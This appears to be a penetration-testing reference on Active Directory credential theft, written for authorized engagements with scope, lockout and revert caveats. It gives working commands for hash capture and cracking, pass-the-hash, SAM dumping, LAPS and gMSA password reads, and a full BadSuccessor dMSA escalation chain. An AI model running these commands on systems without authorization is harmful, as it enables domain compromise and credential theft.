
# AD Credential Access — Credential Theft & Abuse

Scope/ROE and severity caveats: see `ad-methodology`. File-specific: password
spraying/guessing can trigger lockouts — confirm the threshold/window first and
prefer lockout-aware tooling. NTDS.dit dumping and DCSync need DA-equivalent
access (or `DS-Replication-Get-Changes[-All]`), are highly sensitive (every
account's credentials) and loud (DCSync trips SIEM rules on non-DC replication)
— handle exported hashes/NTDS copies as toxic evidence per the engagement's rules.

Exec/job paths for alias-only tools and the operator-provisioned tag: `references/tooling.md` § Exec-safe tool invocations. Capture/relay listeners: `references/relay-lateral-movement.md`
§ Listener Ports.

## Scope

- **Hash-based auth abuse** — Pass-the-Hash, OverPass-the-Hash, Pass-the-Key, NetNTLMv1/v2 capture + cracking/shucking.
- **Managed / computer-account exposure** — LAPS (legacy/Windows), gMSA password reads + Golden GMSA forging, dMSA/BadSuccessor privesc, Shadow Credentials (msDS-KeyCredentialLink + PKINIT).
- **Object / attribute exposure** — GPP cpassword decryption, plaintext in comments/description/UnixUserPassword, pre-created/pre-Windows-2000 computer-account default passwords, DSRM local-admin extraction.
- **Directory database** — NTDS.dit exfil (NTDSUtil/VSS/DiskShadow + parsing), DCSync, reversible-encryption passwords, LSASS memory extraction (incl. PPL/Credential Guard reality and what still works under them), cached domain credentials (DCC2), DPAPI domain backup key + user masterkeys/vault.
- **ACL / ACE abuse** — GenericAll/GenericWrite/WriteDACL/WriteOwner/ForceChangePassword/AddMember/ReadLAPSPassword/ReadGMSAPassword/targeted Kerberoasting/OU + RODC ACL abuse.
- **Spraying** — BadPwdCount-aware, lockout-avoidant, Kerberos pre-auth spraying.

## Hash-based authentication abuse

### Capturing hashes

NetNTLMv1/v2 are challenge-response tokens, not directly usable for PtH —
capture them via LLMNR/mDNS/NBT-NS poisoning or a forced authentication
coercion, then crack or (for v1) shuck them.

```bash
# NetNTLMv2 poisoning — Responder binds fixed poisoner/server ports: operator setup (references/relay-lateral-movement.md § Listener Ports);
# operator-run, exec form: `skill_ref('ad-methodology', 'tooling')` § Exec-safe tool invocations
/opt/tools/Responder/venv/bin/python3 /opt/tools/Responder/Responder.py -I eth0 -v
# or: Inveigh / Invoke-Inveigh on a Windows foothold (a target-side listener: state-change gate)

# Crack
/opt/tools/john/run/john --format=netntlmv2 hash.txt
hashcat -m 5600 -a 3 hash.txt
```

NetNTLMv1 is DES-based and far weaker — if `LmCompatibilityLevel = 0x1` (check via
`reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v lmcompatibilitylevel`), force a
downgrade by coercing a callback (PetitPotam/SpoolSample) at Responder with a fixed challenge
(`1122334455667788` in `Responder.conf`), then submit to shuck.sh/ShuckNT (instant NT-hash if
in HIBP) or crack.sh/hashcat `27000`/`14000` (DES-key KPA).

### Pass-the-Hash (PtH)

NT/NTLM hash used directly in place of a password. Since Vista, PtH to
local admin only works for the built-in RID 500 account unless
`LocalAccountTokenFilterPolicy` is set.

```bash
# netexec
nxc smb 10.2.0.2 -u jarrieta -H 'aad3b435b51404eeaad3b435b51404ee:489a04c09a5debbc9b975356693e179d' -x whoami

# Impacket
psexec.py jarrieta@10.2.0.2 -hashes :489a04c09a5debbc9b975356693e179d    # through a SOCKS pivot: proxychains4 -q -f <conf> psexec.py ...

# mimikatz (Windows) — also works over native RDP with /restrictedadmin
sekurlsa::pth /user:Administrator /domain:contoso.local /ntlm:b73fdfe10e87b4ca5c0d957f81de6863
sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:"mstsc.exe /restrictedadmin"
```

Local SAM extraction for a local admin hash:

```powershell
reg.exe save hklm\sam c:\temp\sam.save
reg.exe save hklm\security c:\temp\security.save
reg.exe save hklm\system c:\temp\system.save
```
```bash
secretsdump.py -sam sam.save -security security.save -system system.save LOCAL
```

### OverPass-the-Hash / Pass-the-Key (PtK)

Use the NT hash (or an AES/DES Kerberos key) to request a TGT instead of using it directly —
turns NTLM-only material into a Kerberos ticket.

Kerberos pre-auth key types, weakest to strongest: DES (`des-cbc-*`,
deprecated, RFC 8429), **RC4** (`arcfour-hmac` — this *is* the NT hash;
overlaps directly with PtH), **AES128**, **AES256**.

**Applicability (check the environment).** DES is disabled since Server 2008 R2 and removed in
Server 2025. RC4 is deprecated, not removed: DC updates from 2026-01-13 add KDCSVC audit events,
and from 2026-04-14 DCs assume AES-SHA1 only for service accounts with no explicit
`msDS-SupportedEncryptionTypes` (KB5073381) — a changed default, not a removal; an explicit RC4
setting (or `DefaultDomainSupportedEncTypes`) still allows it. Before choosing an RC4/NT-hash
Kerberos path, read the account's `msDS-SupportedEncryptionTypes` and the DC's patch level; an
etype-not-supported failure then reflects the environment, not a tool fault — the AES-key variants
below are the fallback. The NT hash stays valid for NTLM.

```bash
# Impacket: request a TGT from an RC4 (NT hash) or AES key
getTGT.py -hashes :1a59bd44fe5bec39c44c8cd3524dee lab.ropnop.com/velociraptor
getTGT.py -aesKey 2ef70e1ff0d18df08df04f272df3f9f93b707e89bdefb95039cddbadb7c6c574 lab.local/Administrator
export KRB5CCNAME=/root/velociraptor.ccache
psexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park

# Rubeus (Windows)
.\Rubeus.exe asktgt /user:Administrator /rc4:<NTLMHASH> /ptt
.\Rubeus.exe asktgt /user:Administrator /aes256:<AESKEY> /opsec /ptt
```

A compromised AES/RC4 key also lets `ticketer.py` mint tickets offline
without touching the DC — full ticket-forging coverage (golden/silver/
diamond/sapphire tickets) is `references/persistence-tickets.md`.

## Managed/computer account credential exposure

### LAPS (Local Administrator Password Solution)

Legacy LAPS stores the cleartext local admin password in the confidential
attribute `ms-Mcs-AdmPwd` (expiry in `ms-Mcs-AdmPwdExpirationTime`).
Windows LAPS (built-in, Server 2025+/Win11 22H2+) adds `msLAPS-Password`
(cleartext), `msLAPS-EncryptedPassword`, and `msLAPS-PasswordExpirationTime`
plus a dedicated "Read LAPS password" extended right — check both attribute
sets. Confidential attributes are readable only by
principals explicitly granted the read right (default: Domain Admins).

```bash
# netexec
netexec ldap 10.10.10.10 -u user -p pass -M laps

# pyLAPS (read and write)
/opt/tools/pyLAPS/venv/bin/python3 /opt/tools/pyLAPS/pyLAPS.py --action get -u 'Administrator' -d 'LAB.local' -p 'Admin123!' --dc-ip 192.168.2.1

# bloodyAD
bloodyAD -u john.doe -d bloody.lab -p Password512 --host 192.168.10.2 get search \
  --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime

# Windows: adsisearcher (no extra tooling needed)
([adsisearcher]"(&(objectCategory=computer)(ms-MCS-AdmPwd=*))").findAll() | % {$_.properties}
```

**Account Operators** can add/modify non-admin groups — since "LAPS ADM"
and "LAPS READ" delegation groups are themselves non-privileged, an Account
Operator can self-add to gain LAPS read rights:

```powershell
Add-DomainGroupMember -Identity 'LAPS READ' -Members 'user1' -Credential $cred -Domain domain.local
```

### gMSA (Group Managed Service Account)

AD rotates the gMSA password automatically (256 bytes, ~30-day interval).
Anyone listed in `msDS-GroupMSAMembership`
(`PrincipalsAllowedToRetrieveManagedPassword`) — or anyone with direct read
on `msDS-ManagedPassword` — can retrieve and decode the current password.

```bash
/opt/tools/gMSADumper/venv/bin/python3 /opt/tools/gMSADumper/gMSADumper.py -u User -p Password1 -d domain.local
netexec ldap 10.10.10.10 -u user -p pass --gmsa
bloodyAD --host 10.10.10.10 -d crash.lab -u john -p 'Pass123*' get search \
  --filter '(ObjectClass=msDS-GroupManagedServiceAccount)' --attr msDS-ManagedPassword
```
```powershell
$gmsa = Get-ADServiceAccount -Identity SVC_ACCOUNT -Properties 'msDS-ManagedPassword'
$mp = ConvertFrom-ADManagedPasswordBlob $gmsa.'msDS-ManagedPassword'
```

**Golden GMSA**: the password is deterministically derived from the KDS root key — every DC can
compute any gMSA's password. Full treatment (offline recompute after a KDS-key theft, the
persistence angle): `references/persistence-tickets.md` § Golden gMSA.

```
GoldenGMSA.exe kdsinfo                     # dump KDS root key(s)
GoldenGMSA.exe gmsainfo --sid <gMSA-SID>   # enumerate target gMSA
GoldenGMSA.exe compute --sid <gMSA-SID>    # compute password (needs privileged/LDAP/offline access)
```

### sMSA SPNs follow a link on your own computer

A standalone MSA's SPNs move to the computer linked to it. With delegated create-computer rights on
an OU (a helpdesk or workstation-join account; the machine-account quota does not give this), writing
`msDS-HostServiceAccount` on your own computer object to name a victim sMSA makes the DC move that
account's SPNs onto it: service tickets for them are then encrypted with your computer's key (the
proof), and the real host loses the service. Read first who may create computers, which sMSAs exist
and who links them, and the DCs' patch level (fixed by the November 2026 DC update): those reads
are the finding to report. The write itself takes a live service's SPNs (`destructive`), and
the DC may not give them back when the link is cleared: run it only on an sMSA the client
names for the test, with its SPN list recorded first to restore it.

### dMSA (delegated Managed Service Account) / BadSuccessor

**Assumption:** who may create an account object cannot decide whose privileges it gets. A
Windows Server 2025 DC treats a dMSA marked as the successor of an account as inheriting that
account's privileges. Server 2025 DCs patched since August 2025 want the link from **both** sides: create
rights on an OU alone do not work. The path needs create rights on an OU **and**
`GenericWrite`/`WriteProperty` on the target account: set the dMSA's two attributes, then the
target's two, and request the dMSA's TGT. No AD CS is needed.

**Read first, and report these when the write is not approved:** a 2025 DC; the OU's
`allowedChildClassesEffective` lists `msDS-DelegatedManagedServiceAccount`; the target's
`allowedAttributesEffective` lists `msDS-SupersededManagedAccountLink` and
`msDS-SupersededServiceAccountState` (`references/recon-bloodhound.md` § Effective rights).
**The writes are gated:** creating the dMSA and writing the target are each `state-change`
(`record_fixture` first). State 2 is what a finished migration leaves on a retired service account
and may break the target's own logons while it stands: prove it on an
account the client names whose logons do not matter, keep the link for one ticket request, then
clear both attributes on the target (normally unset; note them before) and delete the dMSA.
**Not it:** OU create rights without a write on the target, or a domain with no 2025 DC.

```powershell
# Confirm DC is Server 2025
ldapsearch "(&(objectClass=computer)(primaryGroupID=516))" dn,name,operatingsystem

New-ADServiceAccount -Name attacker_dmsa -DNSHostName dontcare.com `
  -CreateDelegatedServiceAccount -PrincipalsAllowedToRetrieveManagedPassword 'attacker-machine$' `
  -path "OU=temp,DC=aka,DC=test"

$dMSA = [ADSI]"LDAP://CN=attacker_dmsa,OU=temp,DC=aka,DC=test"
$dMSA.Put("msDS-DelegatedMSAState", 2)
$dMSA.Put("msDS-ManagedAccountPrecededByLink", "CN=Administrator,CN=Users,DC=aka,DC=test")
$dMSA.SetInfo()

# the other side of the link, on the target itself
$t = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=aka,DC=test"
$t.Put("msDS-SupersededManagedAccountLink", "CN=attacker_dmsa,OU=temp,DC=aka,DC=test")
$t.Put("msDS-SupersededServiceAccountState", 2)
$t.SetInfo()

Rubeus.exe asktgs /targetuser:attacker_dmsa$ /service:krbtgt/aka.test /dmsa /opsec /nowrap /ptt /ticket:<Machine TGT>

# revert at once: clear both on the target (1 = ADS_PROPERTY_CLEAR), then delete the dMSA
$t.PutEx(1, "msDS-SupersededManagedAccountLink", 0); $t.PutEx(1, "msDS-SupersededServiceAccountState", 0); $t.SetInfo()
Remove-ADServiceAccount -Identity attacker_dmsa
```

Requesting a dMSA TGT returns a `KERB-DMSA-KEY-PACKAGE` whose
`previous-keys` field carries the RC4 (NT hash) of the account it
superseded — this makes dMSA abuse a credential-dumping primitive in its
own right wherever that TGT can be had:

```bash
# bloodyAD
bloodyAD --host 192.168.100.5 -d bloody.corp -u jeanne -p 'Password123!' get writable --otype OU
bloodyAD --host 192.168.100.5 -d bloody.corp -u jeanne -p 'Password123!' add badSuccessor dmsADM10
```

SharpSuccessor and NetExec's `badsuccessor` module automate the chain; check that the version at
hand also writes the target's two attributes before reading a failure as "patched".
